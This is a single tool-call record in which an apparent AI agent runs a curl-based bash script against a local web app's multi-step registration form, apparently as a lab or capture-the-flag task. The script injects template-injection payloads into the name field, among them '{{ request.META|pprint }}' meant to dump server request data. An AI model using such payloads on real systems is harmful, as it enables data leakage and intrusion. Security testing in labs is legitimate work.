# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"cd /tmp \u0026\u0026 B=http://127.0.0.1:32965\nflow() {\n NAME=\"$1\"; TAG=\"$2\"; J=/tmp/w_$TAG.txt; rm -f $J\n H1=$(curl -s -c $J $B/accounts/register/step1/); T1=$(echo \"$H1\" | grep -o 'name=\"csrfmiddlewaretoken\" value=\"[^\"]*' | sed 's/.*value=\"//')\n S1=$(curl -s -o /tmp/w1_$TAG.html -w '%{http_code}' -b $J -c $J -X POST $B/accounts/register/step1/ --data-urlencode \"csrfmiddlewaretoken=$T1\" --data-urlencode \"name=$NAME\" --data-urlencode 'password=Passw0rd12345')\n if [ \"$S1\" != \"302\" ]; then echo \"[$TAG] $NAME =\u003e FORM($S1)\"; return; fi\n H2=$(curl -s -b $J -c $J $B/accounts/register/step2/); T2=$(echo \"$H2\" | grep -o 'name=\"csrfmiddlewaretoken\" value=\"[^\"]*' | sed 's/.*value=\"//')\n curl -s -o /dev/null -b $J -c $J -X POST $B/accounts/register/step2/ --data-urlencode \"csrfmiddlewaretoken=$T2\" --data-urlencode 'email=c@example.com'\n S3=$(curl -s -o /tmp/w3_$TAG.html -w '%{http_code}' -b $J -c $J $B/accounts/register/step3/)\n LINE=$(grep -o 'alert(\"Hello.*' /tmp/w3_$TAG.html | head -1 | cut -c1-200)\n echo \"[$TAG] $NAME =\u003e s1=302 s3=$S3 :: $LINE\"\n}\nflow '{% if 1 %}X{% endif %}' t1\nflow '{# c #}Z' t2\nflow '{{ 1 }}{{ 2 }}' t3\nflow '{{ 1|add:\"a\" }}' t4\nflow '{{ request.path }}' t5\nflow '{{ request.META.REQUEST_METHOD }}' t6\nflow '{{ request.GET }}' t7\nflow '{{ request.META|pprint }}' t8","timeout":150},"identifier":"tag_and_filter_tests"}
```

